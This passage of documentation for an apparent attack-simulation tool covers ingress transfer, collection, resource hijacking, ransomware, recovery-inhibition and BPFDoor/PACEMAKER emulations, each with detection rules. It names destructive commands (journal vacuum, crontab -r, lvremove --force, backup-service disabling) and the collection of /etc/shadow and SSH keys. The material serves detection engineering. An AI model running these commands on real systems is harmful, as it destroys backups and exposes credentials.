- `output_file`: Path to save the downloaded file. Default: signalbench_malware_test in a new private directory, `/tmp/signalbench_malware_test_<random>`. A path you name is refused if anything is there, or if another user could replace it
- `log_file`: Path to save download and execution log (default: `/tmp/signalbench_ingress_transfer.log`)
- `execute`: Whether to attempt execution of downloaded file (default: `true`)

Artefacts:
- Downloaded test files (cleaned up automatically after execution)
- Download and execution log file (cleaned up automatically)

Detection opportunities:
- File downloads from known security testing URLs
- Executable files being downloaded and made executable
- Attempt to execute recently downloaded files
- Suspicious file characteristics in downloaded content
### T1105.001 - Suspicious GitHub Tool Transfer

Description:  
Generates telemetry for curl requests to fictional GitHub repositories with hacker-themed names to trigger URL/domain-based anomaly detection systems.

How it works:
1. Randomly generates GitHub repository names with suspicious suffixes (exploit-kit, backdoor-tool, credential-dumper, etc.)
2. All repositories use the 'github.com/simonsigre/' prefix for consistency
3. Attempts curl requests to these fictional repositories (will return 404 but generates telemetry)
4. Creates realistic network request patterns that match tool download behaviour
5. Logs all download attempts and responses. The result is `PARTIAL` when some got no answer and `FAILED` when none did

Parameters:
- `repo_count`: Number of suspicious GitHub repos to attempt downloading from (default: 5)
- `log_file`: Path to save download attempt log (default: /tmp/signalbench_github_downloads.log)

Artefacts:
- GitHub download attempt log file (cleaned up automatically after execution)

Detection opportunities:
- Monitor for curl/wget requests to GitHub repositories with suspicious names
- Detection of URL patterns matching known attack tool repositories
- Network requests to rare or never-before-seen GitHub URLs
- Consecutive GitHub download attempts in short time periods
- URL/domain baseline anomaly detection for github.com/*/exploit-kit, github.com/*/backdoor-tool patterns
- Repository names containing keywords: exploit, backdoor, credential, ransomware, keylogger, botnet, webshell, rootkit, stealer, trojan
- HTTP 404 responses from GitHub repositories (fictional repos)

### T1059 - Possible C2 via dnscat2

Description:  
Downloads and executes a test file named dnscat2 to simulate command and control communications over DNS.

How it works:
1. Uses curl to download a file from the Palo Alto Networks API; if that fails, nothing is executed and the run fails
2. The downloaded file is a test file designed to look like dnscat2, a known C2 tool
3. The file is executed with basic C2 parameters to simulate a command and control session
4. This test intentionally triggers EDR/AV alerts as it uses a real-world C2 simulation file

Parameters:
- `download_url`: URL to download the file from (default uses a Palo Alto Networks test file)
- `output_dir`: Directory for the download and the execution log. Default: a new private directory, `/tmp/signalbench_dnscat2_<random>`. A directory you name is created (0700), or, if it exists, must be yours and not writable by anyone else

Artefacts:
- Downloaded dnscat2 executable (cleaned up automatically after execution)
- C2 execution log file (cleaned up automatically after execution)

Detection opportunities:
- Download of known malicious or suspicious filenames
- Execution of tools known to be used for C2 communications
- DNS traffic patterns consistent with command and control channels
- Creation and execution of files with signatures matching known C2 tools

## COLLECTION Techniques

### T1119 - Automated Collection

Description:  
Looks in seven directories of the host for files that look sensitive, copies them to a staging directory and packs them into an archive, as an attacker does before exfiltration. Nothing leaves the host.

**The files are real.** Run as root, the archive usually holds `/etc/shadow`, `/etc/gshadow`, `/etc/sudoers` and any SSH keys found, until cleanup removes it. The copies and the archive are owner-only, in a private directory. With `--no-cleanup` they stay.

How it works:
1. Lists `$HOME`, `$HOME/.ssh`, `/tmp`, `/var/log`, `/opt`, `/etc` and `/root/.ssh`. Subdirectories are not searched
2. Picks regular files by name: `*.key`, `*.pem`, `*.conf`, `*.db`, `*.sql`, `*.env`, `*.cfg`, `*.config`, `*.ini`, `*.yaml`, `*.yml`, `*.json`, and names containing `secret`, `password`, `id_rsa`, `id_ed25519`, `authorized_keys`, `known_hosts`, `shadow`, `passwd` or `sudoers`
3. Copies each (0600) into a staging directory in a new private directory, `/tmp/signalbench_collection_<random>/`, until `max_files` are copied. Files over `max_file_size` are skipped
4. Archives the staging directory with `tar czf`
5. Writes a JSON report with each file's path, size, modification time and permissions

Parameters:
- `max_files`: Maximum number of files to collect (default: 50)
- `max_file_size`: Maximum file size in bytes to collect (default: 1048576 = 1MB)
- `output_report`: Path to save collection report JSON. Default: signalbench_collection_report.json in the run's private directory. A path you name is refused if anything is there

Artefacts:
- Staging directory, archive and report in `/tmp/signalbench_collection_<random>/`, owner-only (cleaned up automatically)

Detection opportunities:
- One process listing several directories and reading many key, credential and configuration files in a short time (in-process: no `find` or `ls` is started)
- `tar czf` writing an archive under `/tmp` whose members include `shadow` or private keys
- Creation of staging directories in /tmp
- As root, `/etc/shadow`, `/etc/sudoers` or `/root/.ssh` read by a process that is no login, backup or administration tool

## IMPACT Techniques

### T1496 - Resource Hijacking

Description:  
Uses CPU, memory and disk for a short time under the process names of known cryptocurrency miners. No mining and no network traffic.

How it works:
1. Starts `cpu_threads` threads that compute SHA-256 hashes without pause
2. Renames the main process and each thread with `prctl(PR_SET_NAME)` to `xmrig`, `kdevtmpfsi`, `kinsing` or `t-rex`, so `ps`, `/proc/<pid>/comm` and `/proc/<pid>/task/<tid>/comm` show a miner. The original process name comes back when the load ends
3. Allocates `memory_mb` in blocks of up to 100 MB and writes to all of it, so it counts as resident. On a host with little free memory, or in a container or unit near its memory limit, it takes half of what is available, and says so
4. Writes `disk_io_files` files of 1 MB each to a private directory
5. Stops after `duration_seconds`, or at once on a signal, and removes the files

Parameters:
- `duration_seconds`: Duration of resource stress in seconds (max 30) (default: `10`)
- `cpu_threads`: Number of CPU stress threads (max 4) (default: `2`)
- `memory_mb`: Memory to allocate in MB (max 500) (default: `100`)
- `disk_io_files`: Number of temp files for disk I/O stress (max 100) (default: `20`)
- `log_file`: Path to save resource hijacking log (default: `/tmp/signalbench_resource_hijacking.log`)

Artefacts:
- The log and the directory with the 1 MB files (cleaned up automatically)

Detection opportunities:
- Process or thread names of known miners
- Sustained CPU load from a binary that is not a known workload
- `prctl(PR_SET_NAME)` to a name that does not match the executable

### T1486-RANSOM - Data Encrypted for Impact - Safe Ransomware Simulation

**MITRE ATT&CK:** [T1486 -- Data Encrypted for Impact](https://attack.mitre.org/techniques/T1486/)

Description:
Encrypts only newly generated synthetic files in a private session
workspace and renames them to `.locked`. No service stops, recovery
destruction, Windows or ESXi commands. Counts are workload parameters, not
guaranteed Cortex thresholds. Registered through the validation adapter
(`src/techniques/validation/mod.rs`), which replaces the legacy simulation:
its `/proc` enumeration, `systemctl`, LVM, VSS and ESXi steps are not run.

How it works:
1. Creates a new private session directory under `workspace_parent`, `signalbench-lab-<run id>/` (mode 0700; `owner.json`, `evidence.json` and `data/`). A `workspace_parent` other than `/tmp` must be on ext4, XFS or Btrfs
   (filesystem suitability only, not proof of monitoring); `/tmp`, named or
   by default, is accepted and its filesystem recorded
2. `fixture_creation`: creates the first `victim_file_count` files of the
   victim catalog (`VICTIM_FILE_NAMES` in `src/techniques/impact.rs`: 30
   each under `data/Documents/`, `Finance/`, `HR/`, `Engineering/` and
   `Backups/`, in that order, so fewer than 150 fill `Documents/` first),
   their content generated (`generate_victim_content`, about 8-12 KB each),
   and a ChaCha20-Poly1305 key for the run, held in memory only
3. `fixture_encryption_and_rename`: for each file, reads it, encrypts it (a
   new 96-bit nonce prepended), overwrites it in place and renames it to
   `<name>.locked` -- one after another, or with `concurrent=true` one
   thread per fixture directory
4. `synthetic_notes`: writes `HOW_TO_RESTORE_YOUR_FILES.TXT` into each
   fixture directory, a fixed note saying it is a SignalBench lab fixture
   (no payment instructions)
5. `service_stop` and `snapshot_deletion` are recorded as unsupported:
   nothing is stopped, and no LVM, Windows VSS or ESXi command is run

Parameters:
- `workspace_parent` (default `/tmp`): an existing absolute lab directory, under which the new session directory is made. No symlink, `.` or `..` components; `/`, `/etc`, `/usr`, `/bin`, `/sbin`, `/lib`, `/lib64`, `/boot`, `/proc`, `/sys`, `/dev`, `/run` and the safety module's protected paths are refused
- `victim_file_count` (default `150`): synthetic files, an integer 1-150
- `concurrent` (default `false`): `true` or `false` only

Any other parameter (Voltron's three transport fields aside) is refused
before anything runs, dry run included.

Artefacts:
- The session directory: cleanup removes `data/` and keeps `owner.json` and `evidence.json` for correlation (`--no-cleanup` keeps `data/` too)

Detection opportunities:

| Signal cluster | Signal | Rule anchor |
|---|---|---|
| Rename burst | up to 150 renames to `.locked` (`renameat2` with `RENAME_NOREPLACE`) from one PID, across up to 5 directories | `file_extension = "locked"`, rename rate per PID |
| In-place overwrite | each file read, then rewritten with ciphertext before its rename | high-entropy writes to files the same PID just read |
| Ransom notes | `HOW_TO_RESTORE_YOUR_FILES.TXT` created in each fixture directory (5 with the default count) | `file_name = "HOW_TO_RESTORE_YOUR_FILES.TXT"` count per PID |

Not sent, whatever a rule expects: a backup or database service stop,
snapshot or shadow-copy deletion, `/proc/*/cmdline` enumeration, ESXi VM
kills. `evidence.json` records each phase's operation, status, child PID
and exit code -- operations, not sensor receipt or alert generation
([CORTEX-LINUX-VALIDATION.md](CORTEX-LINUX-VALIDATION.md)).

### T1490 - Inhibit System Recovery

**MITRE ATT&CK:** [T1490 -- Inhibit System Recovery](https://attack.mitre.org/techniques/T1490/)

Description:
Simulates the backup-inhibition phase that real ransomware operators run
immediately after disabling EDR (T1562.001) and before encrypting files
(T1486). This cluster — wiping journals, removing crontabs, disabling backup
services, and deleting LVM snapshots — is the behavioral gap most XDR
deployments have the weakest coverage for, because it rarely produces
network noise and requires host telemetry (execve, file writes, inotify)
to detect.

**Threat actor reference:** LockBit 3.0, BlackCat/ALPHV, and Cl0p all run
a variant of this sequence before entering the encryption loop. CISA and
FBI joint advisories from 2023–2024 identify backup deletion as the
strongest pre-encryption indicator available to defenders, because it
reveals operator intent before any file is encrypted.

How it works:

1. **Safety pre-flight** -- calls `guarded_can_write` on the session-owned
   scratch root before any disk write.  Aborts if refused.

2. **Phase 1 -- Journal wipe behavioral signals** -- uses the same two-layer
   strategy as Phase 3 (service-kill) and Phase 4 (LVM deletion):
   - *Log layer*: `journalctl --rotate` and `journalctl --vacuum-time=1s`
     written verbatim to the session log for SIEM string-match rules.
   - *Subprocess layer*: both commands are run with
     `--directory=<session-scratch>/journal`, pointing at a session-owned
     empty subdirectory, which is all `--vacuum-time` then works on.
     `--rotate` is different: it is a request to the running
     systemd-journald and ignores `--directory`.  So that command also
     carries `--signalbench-synthetic-no-op`, an option journalctl rejects
     while it parses its arguments, before it contacts journald.  No real
     system journal is ever rotated or vacuumed.
     `execve(journalctl)` fires in both cases and is captured by
     eBPF/auditd sensors.  The `--vacuum-time=1s` argument matches the
     exact flag documented in LockBit 3.0 post-mortems.

3. **Phase 2 -- Crontab removal behavioral signals** -- uses the same
   two-layer strategy as all other T1490 phases:
   - *Read-only scan*: `crontab -l` as a real subprocess (read-only, safe;
     fires `execve(crontab)` for sensor coverage; content is not logged).
   - *Log layer*: `crontab -r` written verbatim to the session log for
     SIEM string-match rules.
   - *Subprocess layer*: `crontab -r -u signalbench-sim-<session_uuid>`
     targets a user whose name embeds the 32-character session UUID.
     No real user account can have this name; the subprocess fails with
     "crontab: user unknown" (or EPERM on non-root hosts that cannot use
     `-u`), but `execve(crontab)` fires regardless and is captured by
     eBPF/auditd.  The real user's crontab is **never read, written, or
     deleted**; `--no-cleanup` is therefore safe.

4. **Phase 3 -- Backup service disable** -- same two-layer strategy as
   T1486 Phase 0b:
   - *Log layer*: real service names (`rsync`, `bacula-fd`, `veeam-agent`,
     `veeam-transport`, `duplicati`) are written verbatim to the session
     log so SIEM rules that ingest structured logs see `systemctl disable
     rsync` etc. and fire string-match alerts.
   - *Subprocess layer*: the actual subprocess exec uses a session-unique
     synthetic unit name (`signalbench-sim-<service>-<session_uuid>`) that
     cannot match any real systemd unit.  No real service can be disabled;
     `execve(systemctl)` fires and is captured by eBPF/auditd sensors.

5. **Phase 4 -- LVM snapshot removal** -- three sub-phases:
   - **LVM enumeration** (`vgdisplay`, `lvdisplay`) as real subprocesses
     (read-only, safe; fires `execve` for sensor coverage).
   - **LVM delete** -- `lvremove --force` as a real subprocess.  The target
     LV path embeds the 32-character session UUID:
     `/dev/sbsim-NOSUCHVG-<session_uuid>/sbsim-backup-snap`.  Collision
     with any real LV is impossible.  Fails with "Volume group not found"
     or ENOENT; `execve` is the sensor signal.  The realistic command
     (`lvremove --force /dev/vg0/backup-snap`) is written to the session
     log for SIEM string-match coverage.
   - **VG delete** -- `vgremove --force` as a real subprocess with a
     session-UUID-embedded VG name (`sbsim-NOSUCHVG-<session_uuid>`).
     Same guarantee: collision impossible; `execve` fires regardless.
     Realistic command (`vgremove --force vg_backup`) written to log.

6. **Phase 5 -- Marker file** -- writes `backup_deleted.log` into the
   session scratch directory.  File-integrity monitors and SIEM rules that
   watch `/tmp` for newly created `.log` files detect this as a T1490
   artifact indicator.

Parameters:
- None (no tunable parameters; all signal clusters are always emitted)

Artefacts:
- Session scratch directory `/tmp/signalbench-t1490-<session>/` containing:
  - `signalbench_t1490.log` (session log; 0600 permissions)
  - `backup_deleted.log` (T1490 marker file)
- All artefacts removed by a single `remove_dir_all` during cleanup

Detection opportunities:

| Signal cluster | Signal | Rule anchor |
|---|---|---|
| Journal wipe | `journalctl --rotate` subprocess | `actor_process_image_name="journalctl" AND cmdline contains "--rotate"` |
| Journal wipe | `journalctl --vacuum-time=1s` subprocess | `actor_process_image_name="journalctl" AND cmdline contains "--vacuum-time"` |
| Crontab removal | `crontab -r` subprocess | `actor_process_image_name="crontab" AND cmdline contains "-r"` |
| Service disable | `systemctl disable <backup-service>` subprocess | `actor_process_image_name="systemctl" AND cmdline contains "disable"` AND service in backup list |
| LVM enumeration | `vgdisplay`, `lvdisplay` subprocess | `process_name IN ("vgdisplay","lvdisplay")` from non-root management process |
| LVM delete | `lvremove --force` subprocess | `process_name="lvremove" AND cmdline contains "--force"` |
| VG delete | `vgremove --force` subprocess | `process_name="vgremove" AND cmdline contains "--force"` |
| Marker file | `backup_deleted.log` created in `/tmp` | `file_name="backup_deleted.log" AND file_path ~= "^/tmp/"` |

**XQL detection skeleton (Cortex XSIAM):**

```xql
// Rule 1: Journal wipe sequence
dataset = xdr_data
| filter event_type = PROCESS and
  action_process_image_name = "journalctl" and
  (
    causality_actor_process_command_line contains "--vacuum-time" or
    causality_actor_process_command_line contains "--rotate"
  )
| comp count() as journal_ops by actor_process_instance_id, bin(_time, 60s)
| filter journal_ops >= 1

// Rule 2: Crontab removal
dataset = xdr_data
| filter event_type = PROCESS and
  action_process_image_name = "crontab" and
  causality_actor_process_command_line contains "-r"

// Rule 3: Backup service disable sequence
dataset = xdr_data
| filter event_type = PROCESS and
  action_process_image_name = "systemctl" and
  causality_actor_process_command_line contains "disable" and
  (
    causality_actor_process_command_line contains "rsync" or
    causality_actor_process_command_line contains "bacula" or
    causality_actor_process_command_line contains "veeam" or
    causality_actor_process_command_line contains "duplicati"
  )
| comp count() as disables by actor_process_instance_id, bin(_time, 30s)
| filter disables >= 2

// Rule 4: LVM snapshot deletion cluster
dataset = xdr_data
| filter event_type = PROCESS and
  (
    (action_process_image_name = "lvremove" and
     causality_actor_process_command_line contains "--force") or
    (action_process_image_name = "vgremove" and
     causality_actor_process_command_line contains "--force") or
    action_process_image_name in ("vgdisplay", "lvdisplay")
  )

// Rule 5: T1490 marker file in /tmp
dataset = xdr_data
| filter event_type = FILE and
  file_name = "backup_deleted.log" and
  file_path ~= "^/tmp/"
```

Cleanup:
- All five phases use synthetic targets (journal `--directory`, crontab `-u`,
  systemctl synthetic units, LVM synthetic paths) so no real system state
  was modified.  Cleanup is a single `remove_dir_all` on the session scratch
  directory, removing the session log and the marker file.
- Cleanup runs automatically after each technique execution.  Pass
  `--no-cleanup` to retain artefacts for inspection (safe, because no real
  state was modified — the crontab is never touched).

## SOFTWARE Simulations

The SOFTWARE category contains simulations of known malware families identified in the MITRE ATT&CK framework. These simulations use embedded helper binaries that match YARA signatures and behavioural patterns of real malware while remaining completely benign and safe to execute.

### S1109 - PACEMAKER

**EXPERIMENTAL: This implementation represents a research-grade simulation of PACEMAKER malware behaviour. Whilst the binary contains exact YARA signature matches and simulates documented credential-stealing techniques, there is no guarantee that endpoint detection and response (EDR) tools will generate alerts. This simulation has been developed to match Mandiant's technical documentation as closely as possible for security analytics research and training purposes.**

Description:  
Deploys a benign simulation of the PACEMAKER credential stealer that matches YARA signatures and behavioural patterns documented in the Mandiant April 2021 Pulse Secure APT investigation. This simulation contains an embedded 64-bit ELF binary with YARA signature strings and simulates the /proc filesystem credential scraping behaviour used by UNC2630 (suspected APT5) in attacks against U.S. Defense Industrial Base companies.

**Attribution:**  
PACEMAKER was used by threat group UNC2630 from August 2020 through March 2021 against U.S. Defense Industrial Base (DIB) companies. Mandiant assesses that UNC2630 operates on behalf of the Chinese government and may have ties to APT5. The malware was part of a sophisticated toolkit alongside SLOWPULSE, RADIALPULSE, THINBLOOD, and ATRIUM used to compromise Pulse Secure VPN appliances and harvest credentials for lateral movement into victim networks.

**Background:**  
PACEMAKER is a credential-stealing malware documented in Mandiant's April 19, 2021 report "Check Your Pulse: Suspected APT Actors Leverage Authentication Bypass Techniques and Pulse Secure Zero-Day". The malware reads process memory via the /proc filesystem to extract authentication credentials from Pulse Secure VPN daemon processes. It writes harvested credentials to files in /tmp with `.statementcounters` extensions to blend in with legitimate Pulse Secure system files, making detection more difficult.

The malware specifically targets authentication realms used by Pulse Secure VPN including LDAP, RADIUS, and ACE authentication systems, extracting usernames, passwords, and authentication tokens from process memory.

How it works:
1. Extracts an embedded 64-bit ELF binary to /tmp/signalbench_sim-pacemaker_<random>/signalbench_sim-pacemaker (a private 0700 directory)
2. The binary contains YARA signature strings matching FE_APT_Trojan_Linux_PACEMAKER rules:
   - `/proc/%d/mem` - Used to read process memory for credential extraction
   - `/proc/%s/maps` - Used to locate credential data in memory regions
   - `/proc/%s/cmdline` - Used to identify target Pulse Secure daemon processes
   - `Name:%s || Pwd:%s || AuthNum:%s` - Credential format string for harvested data
3. Creates a launcher script based on the documented PACEMAKER launcher (SHA256: 4c5555955b2e6dc55f52b0c1a3326f3d07b325b112060329c503b294208960ec). Note: The generated script uses different paths (/tmp/signalbench_sim-pacemaker instead of /home/bin/memread) and includes comments, so it will not produce an exact SHA256 match to the original. The functional behaviour remains identical.
4. Simulates realistic /proc filesystem inspection behaviour:
   - Reads /proc/self/maps to simulate memory region scanning
   - Reads /proc/self/cmdline to simulate process identification
   - Attempts to access /proc/self/mem to simulate credential extraction
5. Executes the simulation with parameters: `-t <timeout> -m 16 -s 2` (mimicking memread utility)
6. Creates three credential harvesting files matching Mandiant documentation:
   - /tmp/signalbench_sim_dsactiveuser.statementcounters
   - /tmp/signalbench_sim_dsstartssh.statementcounters
   - /tmp/signalbench_sim_dsserver-check.statementcounters

Parameters:
- `timeout`: Timeout in seconds for memread simulation (default: 3)
- `memory_size`: Memory read size in MB (default: 16)
- `scan_interval`: Memory scan interval in seconds (default: 2)

Artefacts:
- /tmp/signalbench_sim-pacemaker_<random>/signalbench_sim-pacemaker (ELF binary with YARA signatures, cleaned up automatically)
- /tmp/signalbench_sim-pacemaker_<random>/signalbench_sim-pacemaker-launcher.sh (bash launcher script, cleaned up automatically)
- /tmp/signalbench_sim_dsactiveuser.statementcounters (credential file, cleaned up automatically)
- /tmp/signalbench_sim_dsstartssh.statementcounters (credential file, cleaned up automatically)
- /tmp/signalbench_sim_dsserver-check.statementcounters (credential file, cleaned up automatically)

**YARA Detection:**
This simulation is designed to trigger YARA rules from the Mandiant/FireEye PulseSecure APT report:
- `FE_APT_Trojan_Linux_PACEMAKER`: Detects ELF binaries with proc filesystem strings and credential format
- `FE_APT_Trojan_Linux32_PACEMAKER`: Detects 32-bit ELF binaries with specific x86 byte patterns

To test YARA detection:
```bash
# Run simulation with artefacts preserved
signalbench run S1109 --no-cleanup

# Scan with YARA rules
yara -s pacemaker_rules.yar /tmp/signalbench_sim-pacemaker_*/signalbench_sim-pacemaker
```

Detection opportunities:
- YARA signature detection (FE_APT_Trojan_Linux_PACEMAKER rules)
- File creation patterns: `/tmp/signalbench_sim_ds*.statementcounters` here, `/tmp/ds*.statementcounters` for the real malware
- Execution of binaries from /tmp directory
- Process memory access patterns (/proc/*/mem, /proc/*/maps access)
- Suspicious process names or command-line arguments
- File naming patterns matching known APT artefacts
- Behavioural analysis of credential harvesting activities

**References:**
- Mandiant Report: "Suspected APT Actors Leverage Bypass Techniques, Pulse Secure Zero-Day"
- MITRE ATT&CK Software: https://attack.mitre.org/software/S1109/

### S1161 - BPFDoor

**EXPERIMENTAL: Coverage probe for the BPFDoor Linux backdoor family. This implementation
performs the BPFDoor-defining mechanism in full (real AF_PACKET raw socket + real cBPF filter
attached via SO_ATTACH_FILTER, real process masquerading via PR_SET_NAME, real PID file
written to /var/run/) so BPFDoor-specific YARA / EDR signatures fire as they would against
the real malware. It is NOT a functional implant -- the magic-packet trigger callback is
provably inert, the raw socket is hard-bound to the lo interface, the listen window is hard-
capped at 30 seconds, and there is no fork/exec/iptables/shell path. Whether a given EDR will
alert is determined entirely by the EDR's BPFDoor coverage; there is no guarantee.**

Description:  
Real BPFDoor coverage probe. Opens an AF_PACKET raw socket with the cBPF filter program
documented in the public BPFDoor analyses attached via SO_ATTACH_FILTER (filter contains the
published magic constants 0x5293 / 0x7255 / 0x39393939 at the protocol-specific payload
offsets). Masquerades the process name (PR_SET_NAME) as one of the documented BPFDoor daemons
(/sbin/udevd, /usr/sbin/atd, /usr/sbin/kdmflush, /usr/sbin/dhcpd, /usr/sbin/auditd, etc.) and
writes one of the documented BPFDoor PID filenames (haldrund.pid / kdmtmpflush.pid /
xinetd.lock / gdm.pid) to /var/run/. Embeds the standard BPFDoor YARA fodder strings
("justforfun", "HOME=/tmp", "HISTFILE=", "MYSQL_HISTFILE=", "TERM=xterm-256color", "/bin/sh")
in both the binary's .rodata and the running process's working memory.

**Attribution:**  
BPFDoor (also tracked as `JustForFun` / `Red Menshen` activity) is a Linux backdoor first
publicly documented in 2022 (PwC threat intelligence) and attributed to the Red Menshen /
Earth Bluecrow / DecisiveArchitect cluster, with Chinese-nexus linkages reported by multiple
vendors. Active since at least 2018, BPFDoor has been observed in long-running campaigns
against telecommunications, government, and educational targets across the Middle East and
Asia. It is notable as one of the first widely-analysed Linux backdoors to use a cBPF socket
filter as its command-and-control trigger, allowing the implant to remain entirely passive
(no open listening port visible to `netstat`/`ss`/`lsof`) until a magic packet arrives at any
network interface.

**Background:**  
The BPFDoor TTP cluster combines five distinctive traits, all of which this probe exercises:
1. **Raw packet capture via AF_PACKET socket** with `SOCK_RAW` and `htons(ETH_P_ALL)`, so
   the implant can observe every packet on the host regardless of destination port.
2. **cBPF filter attached via `setsockopt(SO_ATTACH_FILTER, ...)`** that drops everything
   except packets carrying the magic constant at a fixed protocol-specific payload offset.
   The filter bytecode is what YARA rules over /proc/<pid>/maps key on.
3. **Process masquerading** via `prctl(PR_SET_NAME, ...)` so `/proc/<pid>/comm` (and
   therefore `ps` output) shows the name of a benign system daemon while the binary path
   under /proc/<pid>/exe is unrelated.
4. **PID file naming** that mimics canonical service PID files but corresponds to no real
   service (haldrund.pid, kdmtmpflush.pid, xinetd.lock, gdm.pid).
5. **Magic-packet wake-up** that decodes a password, source IP, and source port from the
   payload, then opens a reverse connection or sets up an iptables NAT redirect for a bind
   shell. This probe omits the wake-up payload entirely (the trigger is inert).

How it works:
1. Verifies CAP_NET_RAW (root); cleanly skips with reason on unprivileged invocations
   because `socket(AF_PACKET, SOCK_RAW, ...)` cannot be created without it.
2. Validates the operator-supplied `masquerade_name` and `pid_filename` parameters against
   the documented BPFDoor sets; arbitrary names are refused (this is not a generic
   process-spoofing primitive -- that is T1036-PROC's role).
3. Opens the raw packet socket: `socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL))`.
4. Hard-binds the socket to the loopback interface via
   `setsockopt(SO_BINDTODEVICE, "lo")` and `bind(2)`. The bind is the primary safety guard --
   the socket then sees no traffic of any other interface, so no real magic packet can reach
   the (inert) trigger. (Linux does not apply SO_BINDTODEVICE to packet sockets; it is there
   as telemetry.)
5. Attaches a real cBPF filter program built from `build_bpfdoor_filter()`. The filter
   accepts IPv4 packets carrying the documented magic at the protocol-specific offset
   (TCP at offset 54, UDP at offset 42, ICMP 32-bit at offset 38) and drops everything else.
   Even though the filter accepts on magic, the trigger callback is inert and the lo bind
   prevents real network traffic from reaching the filter to begin with.
6. Masquerades the process via `prctl(PR_SET_NAME, basename)` -- the basename of the
   configured daemon path, truncated to the 15-character PR_SET_NAME limit. `/proc/self/comm`
   then reads as the masquerade name.
7. Writes one of the documented BPFDoor PID filenames to /var/run/ containing the current
   PID. Refuses to overwrite an existing file at that path (safety against collision with a
   real haldrund.pid etc. that someone may have legitimately created).
8. Touches the inert trigger function once (so its symbol survives LTO) and logs the
   BPFDoor YARA fodder strings to runtime memory so they appear in both .rodata and the
   process's working RSS.
9. Holds the raw socket + filter open for `listen_seconds` (default 5, hard-capped at 30
   regardless of operator config). This is the EDR-visible "BPFDoor sitting on a raw socket"
   window.
10. Closes the socket (which detaches the BPF filter) and writes a session log under
    /tmp/signalbench_bpfdoor_<random>/run.log. Cleanup removes the PID file and the
    session directory.

Commands executed:
```
socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL))
setsockopt(SO_BINDTODEVICE, "lo")                         [telemetry]
bind(AF_PACKET, ifindex of lo)                            [safety envelope]
setsockopt(SO_ATTACH_FILTER, <cBPF, magic 0x5293/0x7255/0x39393939>)
prctl(PR_SET_NAME, "udevd")                               [or chosen masquerade]
write       /var/run/haldrund.pid                         [or chosen pid_filename]
<passive listen for listen_seconds; filter drops all on lo>
close       <packet socket>                               [implicit BPF detach]
```

Parameters:
- `masquerade_name`: Process name to set via PR_SET_NAME. Must be one of the documented
  BPFDoor daemons: `/sbin/udevd`, `/usr/sbin/atd`, `/usr/sbin/kdmflush`, `/usr/sbin/dhcpd`,
  `/usr/sbin/auditd`, `/usr/lib/systemd/systemd-journald`, `/usr/libexec/postfix/master`.
  Default: `/sbin/udevd`
- `pid_filename`: PID filename written under /var/run/. Must be one of the documented
  BPFDoor filenames: `haldrund.pid`, `kdmtmpflush.pid`, `xinetd.lock`, `gdm.pid`. Default:
  `haldrund.pid`
- `listen_seconds`: Duration to hold the raw socket + cBPF filter open after setup. Hard-
  capped at 30s regardless of value. Default: 5

Artefacts:
- /var/run/<pid_filename> (PID file matching one of the documented BPFDoor names, removed on
  cleanup)
- /tmp/signalbench_bpfdoor_<random>/run.log (session audit log)
- /tmp/signalbench_bpfdoor_<random>/ (session directory, removed on cleanup)

**YARA / detection signatures keyed on:**
- The cBPF filter bytecode (magic constants 0x5293, 0x7255, 0x39393939 at the documented
  payload offsets) -- visible to YARA scans over /proc/<pid>/maps and to kernel BPF program
  dumps (`bpftool prog dump`).
- The embedded BPFDoor strings: "justforfun", "HOME=/tmp", "HISTFILE=", "MYSQL_HISTFILE=",
  "TERM=xterm-256color", "/bin/sh".
- One of the documented daemon names appearing in `/proc/<pid>/comm` while `/proc/<pid>/exe`
  is NOT the canonical path for that daemon (the classic BPFDoor masquerade tell).
- Presence of one of the BPFDoor PID filenames in /var/run/ that does not belong to a real
  installed service.

**Safety envelope (hard-coded, not operator-overridable):**
- Raw socket is bound to the `lo` interface only, with bind(2).
- Magic-packet trigger callback is provably inert: no fork, no execve, no iptables, no
  /bin/sh, no callback connection -- just a debug log line and return.
- Listen window is hard-capped at 30 seconds.
- `masquerade_name` and `pid_filename` are restricted to the documented BPFDoor sets.
- No filesystem mutation outside /tmp/signalbench_bpfdoor_<random>/ and one PID file at
  /var/run/<documented-name>.
- No self-unlink, no timestamp manipulation, no anti-forensic side effects.

To test YARA / EDR detection:
```bash
# Run probe with artefacts preserved
sudo signalbench run S1161 --no-cleanup

# YARA scan with a public BPFDoor rule
sudo yara -s bpfdoor_rules.yar /proc/$(pgrep -f udevd)/maps

# Inspect the loaded cBPF program (requires root + kernel 5.x+)
sudo bpftool prog dump

# Confirm the masquerade
cat /proc/$(pgrep -f udevd)/comm
ls -la /proc/$(pgrep -f udevd)/exe
ls -la /var/run/haldrund.pid
```

Detection opportunities:
- `socket(AF_PACKET, SOCK_RAW, ETH_P_ALL)` syscall from a non-system process (rare for any
  process that is not a packet-capture tool or a network agent).
- `setsockopt(SO_ATTACH_FILTER, ...)` loading a cBPF program -- the kernel BPF program is
  visible via `ss -e0p` and `bpftool prog dump`.
- YARA matches over /proc/<pid>/maps on the magic constants or BPFDoor strings.
- Process whose `/proc/<pid>/comm` reads as a system daemon but whose `/proc/<pid>/exe`
  path is unrelated.
- Presence of BPFDoor PID filenames (haldrund.pid, kdmtmpflush.pid, xinetd.lock, gdm.pid)
  in /var/run/ that do not correspond to a real installed service.
- eBPF-LSM / Falco / Tetragon rules hooking the `bpf()` or `setsockopt()` syscalls --
  catches the filter-load syscall pair regardless of process name.
- The `snapattack/bpfdoor-scanner` defensive tool is specifically designed to detect this
  TTP cluster from the outside (active network probing).

**References:**
- Elastic Security Labs: "A peek behind the BPFDoor"
  (https://www.elastic.co/security-labs/a-peek-behind-the-bpfdoor)
- Sandfly Security: "BPFDoor: An evasive Linux backdoor -- technical analysis"
  (https://sandflysecurity.com/blog/bpfdoor-an-evasive-linux-backdoor-technical-analysis)
- Qualys Threat Research: "Simple script to detect the stealthy nation-state BPFDoor"
  (https://blog.qualys.com/vulnerabilities-threat-research/2022/08/01/heres-a-simple-script-to-detect-the-stealthy-nation-state-bpfdoor)
- Rapid7 Threat Research: "BPFDoor in telecom networks: sleeper-cells threat research report"
  (https://www.rapid7.com/blog/post/tr-bpfdoor-telecom-networks-sleeper-cells-threat-research-report/)
- Nikhil Hegde: "cBPF-based BPFDoor analysis"
  (https://nikhilh-20.github.io/blog/cbpf_bpfdoor/)
- gwillgues: public reference C source (https://github.com/gwillgues/BPFDoor)
- snapattack: bpfdoor-scanner defensive tool (https://github.com/snapattack/bpfdoor-scanner)
- MITRE ATT&CK Software: https://attack.mitre.org/software/S1161/

